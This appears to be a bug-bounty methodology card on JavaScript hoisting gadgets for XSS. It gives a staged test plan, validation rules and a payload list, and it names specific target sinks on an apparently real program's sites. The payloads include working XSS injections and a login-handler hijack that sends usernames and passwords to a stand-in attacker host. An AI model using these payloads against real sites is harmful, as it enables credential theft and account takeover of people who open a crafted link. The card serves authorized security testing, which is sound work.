# JS Hoisting Gadgets for XSS (ReferenceError fixing & handler hijack)

`pentesting-web/xss-cross-site-scripting/js-hoisting.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/js-hoisting.md)

> JavaScript hoisting lets an XSS injection declare missing functions/vars/imports so that code using undeclared identifiers no longer throws, allowing the injected expression to execute (and to hijack later handlers).

## Fire when you see (fingerprints)
- Reflected injection lands mid-script, inside or after a call to an undeclared identifier (e.g. vulnerableFunction('test','<INJECT>'))
- Injection context throws ReferenceError/TypeError instead of running
- Sink wrapped in try{ x.y(...) }catch{} that swallows your payload
- Top-level inline <script> defines critical handlers (DoLogin etc.) after injection point


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* find a reflected param whose value lands mid-`<script>` (or inside an `eval`'d string) sitting inside/after a call to an *undeclared* identifier, and confirm it currently throws instead of running · *expect:* `Uncaught ReferenceError: X is not defined` / `TypeError` in DevTools console with your marker reflected into the script body (or the sink wrapped in `try{…}catch{}` that swallows it) · *→* pass: P1 · fail: reflection lands in HTML body not JS → plain Reflected/DOM XSS card, not hoisting, stop.
- [P0.2] proxy on (Burp/CDP), DevTools console open, own test account (needed only for the handler-hijack rung — you steal your *own* creds); capture clean baseline of the reflecting request + the exact surrounding script source. The www `@js:` sink is unauth single-GET — keep it to your own browser.

**P1 · Surface mapping**
- [P1.1] Known www client-side `eval()` sink: `?wiz_product|esv_product|utm_product=@js:…` (f/#13100531, unauth, single GET, no CSP) — map which identifiers the surrounding template references; note `const/let` inside `eval` are block-scoped (card Notes), so a true global binding needs an injected `<script>` element.
- [P1.2] Any server-reflected param rendered into an inline `<script>` string literal — `igSanitizeHtml` escapes `&<>` but NOT quotes (2026-07-09), so a `'`/`"` breakout into JS context is live. Enumerate locale/product/tracking echoes on www (Vue) and news (Nuxt) inline/hydration scripts.

**P2 · Detection probes**
- [P2.1] *trigger:* earlier call to an undeclared *function* throws · *do:* append a function-declaration gadget after the sink (see `function vulnerableFunction(){}` in Payloads) · *expect:* the ReferenceError disappears and your benign marker runs · *→* pass: P3 · fail: P2.2.
- [P2.2] *trigger:* undeclared *var* read throws · *do:* declare the missing `var` (see `var a=1` gadget in Payloads) · *expect:* value reads as `undefined`, script continues, marker runs · *→* pass: P3 · fail: P2.3.
- [P2.3] *trigger:* nested undeclared method `x.y(1,INJ)` and/or `try{}catch{}` wraps the sink · *do:* pre-declare the identifier so the call parses and your expression runs before the Type/ReferenceError (see the `prompt());function x(){}//` try/catch-bypass gadget) · *expect:* marker fires despite the swallowing catch. (Properties are NOT hoisted — `x.cookie(INJ)` cannot be fixed this way; card Notes.)

**P3 · Confirmation**
- [P3.1] *do:* baseline = marker alone (→ ReferenceError, no exec); one-changed-variable = same marker + the single hoisting declaration appended, nothing else differs · *expect:* the benign marker (`alert(document.domain)` / `console.log`) fires ONLY in the second → hoisting gadget is real · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* exec proof via the confirmed gadget — `alert(document.domain)` or `console.log(document.cookie.length)` · *expect:* script-context JS execution in the page origin · floor: benign marker only, your own browser.
- [P4.2] *do:* lock a handler name with `const` before the page's later top-level `function` declaration (see const-binding gadget) · *expect:* your binding wins and the legit later `function DoLogin(){}` cannot rebind · floor: demonstrate on your own session only.

**P5 · Escalation & chaining**
- [P5.1] *do:* replace the locked handler with a credential-stealer arrow fn (see `const DoLogin=()=>{fetch(...)}` gadget) and submit *your own* dummy creds · *expect:* your own test creds land at your collector → unauth RXSS → authed-action/credential-theft ceiling (effective ATO of whoever opens the crafted URL) · chain: Reflected XSS / DOM XSS (card Related) · floor: controlled-account only, one capture proves it, stop — never against a real user.
- [P5.2] *do:* for a nested `x.y.z(1,INJ)` sink, supply the missing object via a static import of an attacker module exposing `x.y.z→eval(param)` (see `import {x} from "…"` gadget) · *expect:* attacker-module-controlled exec · boundary: dynamic `import()` is evaluated in place (not hoisted) and the import-in-the-middle wrapper path is CVE-2023-38704, a *different* bug — do not conflate (card Notes/Related).

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: baseline req/resp (ReferenceError, no exec) + modified req/resp (gadget appended, marker fires) with the single changed variable called out; DevTools console screenshot of the marker firing; HAR; for the hijack rung, before/after showing your-own-cred capture. Video PoC preferred (program intake). Run the 8-gate; severity = demonstrated ceiling (benign-marker exec = reflected XSS; proven handler-hijack cred-theft on own account = XSS→ATO-on-interaction), not imagined. Redact cookies/own-creds per evidence-hygiene.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control (e.g. a CSP, or quote-escaping that defeats the breakout) + evidence ref to this card's `## Live results` and engagement hunt memory. Refutations are first-class — a sink that reflects but never throws (no undeclared-identifier gadget needed) is a refute-here *for hoisting specifically*; log it so the next session doesn't re-fire the gadget there.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator (headless browser) replays baseline = the marker alone (→ `Uncaught ReferenceError`/`TypeError`, no execution) vs the one changed variable = the SAME marker plus the single hoisting declaration appended (nothing else differs); a benign DOM marker EXECUTES only in the second (sentinel `window.__x=1` / `console.log` observed in the page origin), not that the payload appears in the HTML. Marker-executes-with-gadget-and-not-without = the hoisting gadget is real.
- **Success shapes:** per hoisting type — a function-declaration gadget fixing an undeclared-function call (`…); function vulnerableFunction(a,b){return 1};`), a `var` gadget for an undeclared read (`…); var a = 1; …`), an undeclared class fixed by declaring it as a hoisted function, the try/catch-survive gadget (`prompt()) ; function x(){} //` — pre-declare so the call parses and the expression runs before the `TypeError`), and the `const`-lock that preempts a later top-level `function` (e.g. `DoLogin`). TRUE negatives (do not fire the gadget): properties are NOT hoisted (`x.cookie(INJ)` is unfixable this way); `const/let` inside `eval()` are block-scoped (a true global needs an injected `<script>`); a reflection landing in the HTML body (plain Reflected/DOM XSS, not hoisting) and a sink that reflects but never throws are refute-here FOR HOISTING specifically.
- **Benign proof (floor):** DOM marker only (`window.__x`/`console.log`), never `alert/confirm/prompt` (freezes headless automation); the handler-hijack rung steals the operator's OWN dummy creds to the operator's OWN collector, one capture then stop — never against a real user; own browser/session only.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: benign-marker execution in page context = Reflected XSS; a proven `const`-lock handler-hijack capturing own-account creds = XSS→ATO-on-interaction (effective takeover of whoever opens the crafted URL). The static-import nested-sink rung is attacker-module exec — do NOT conflate it with CVE-2023-38704 (import-in-the-middle, a different bug). Victim-interaction (opens the URL) is recorded as precondition, not folded into the band.
- **Fallback:** clean deterministic oracle (DOM marker executes only with the hoisting declaration appended).

**Dedup:** per-input · key = each reflected sink landing mid-`<script>` / inside an `eval`'d string (host + route-template + the injected param and the surrounding undeclared-identifier context) — each injectable JS-context sink is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Observe ReferenceError 'X is not defined' in console when injecting - signals a hoisting gadget candidate
- KNOXSS v3.6.5 hoisting test cases surface hoist-based gadgets against RXSS contexts that throw ReferenceError/TypeError


## Exploitation
- Function declarations are hoisted (type 1) - declare the missing function in your injection so the earlier call does not throw: param='-alert(1)-''); function vulnerableFunction(a,b){return 1};
- var is hoisted (type 2 = undefined) - define a missing var: test'); var a = 1; alert(1);
- An undeclared class used with new cannot be declared later as a class, but CAN be fixed by declaring it as a hoisted function
- Nested undeclared methods x.y.z(1,INJ): inject a static import of an attacker module exposing x.y.z->eval(param)


## Escalation
- Bypass try/catch exception handling: pre-declare identifier so call is parsed and your expression runs before the TypeError - prompt()) ; function x(){} //
- Lock a name with const before a later function declaration so the legit handler (e.g. DoLogin) cannot rebind - replace it with a credential-stealing arrow function -> RXSS to credential stealer


## Bypasses
- Fix ReferenceError that would abort the script
- Survive try{}catch{} wrappers around the sink
- Override/preempt later top-level function declarations via const binding


## Payloads
```
'-alert(1)-''); function vulnerableFunction(a,b){return 1};
test'); var a = 1; alert(1);
x.y(1,alert(1));function x(){}//
");import {x} from "https://example.com/module.js"//
prompt()) ; function x(){} //  (try/catch bypass)
const DoLogin = () => { fetch('https://attacker.example/?u='+user+'&p='+pwd) }  (handler hijack)
```


## Tools
- KNOXSS v3.6.5 (hoisting override / ReferenceError-fixing test cases)


## Notes
- Script must be syntax-error-free to run; hoisting only fixes runtime (ReferenceError) failures, not syntax errors
- Properties are NOT hoisted - test.cookie('x','INJ') cannot be fixed by injecting after it
- const/let inside eval() are block-scoped and won't create global bindings - inject a new <script> element for a true global const
- Related but NOT hoisting: dynamic import() is evaluated in place (not hoisted); old import-in-the-middle wrapper gen = CVE-2023-38704 path-traversal/RCE


## Related
- Reflected XSS
- DOM XSS
- CVE-2023-38704 import-in-the-middle
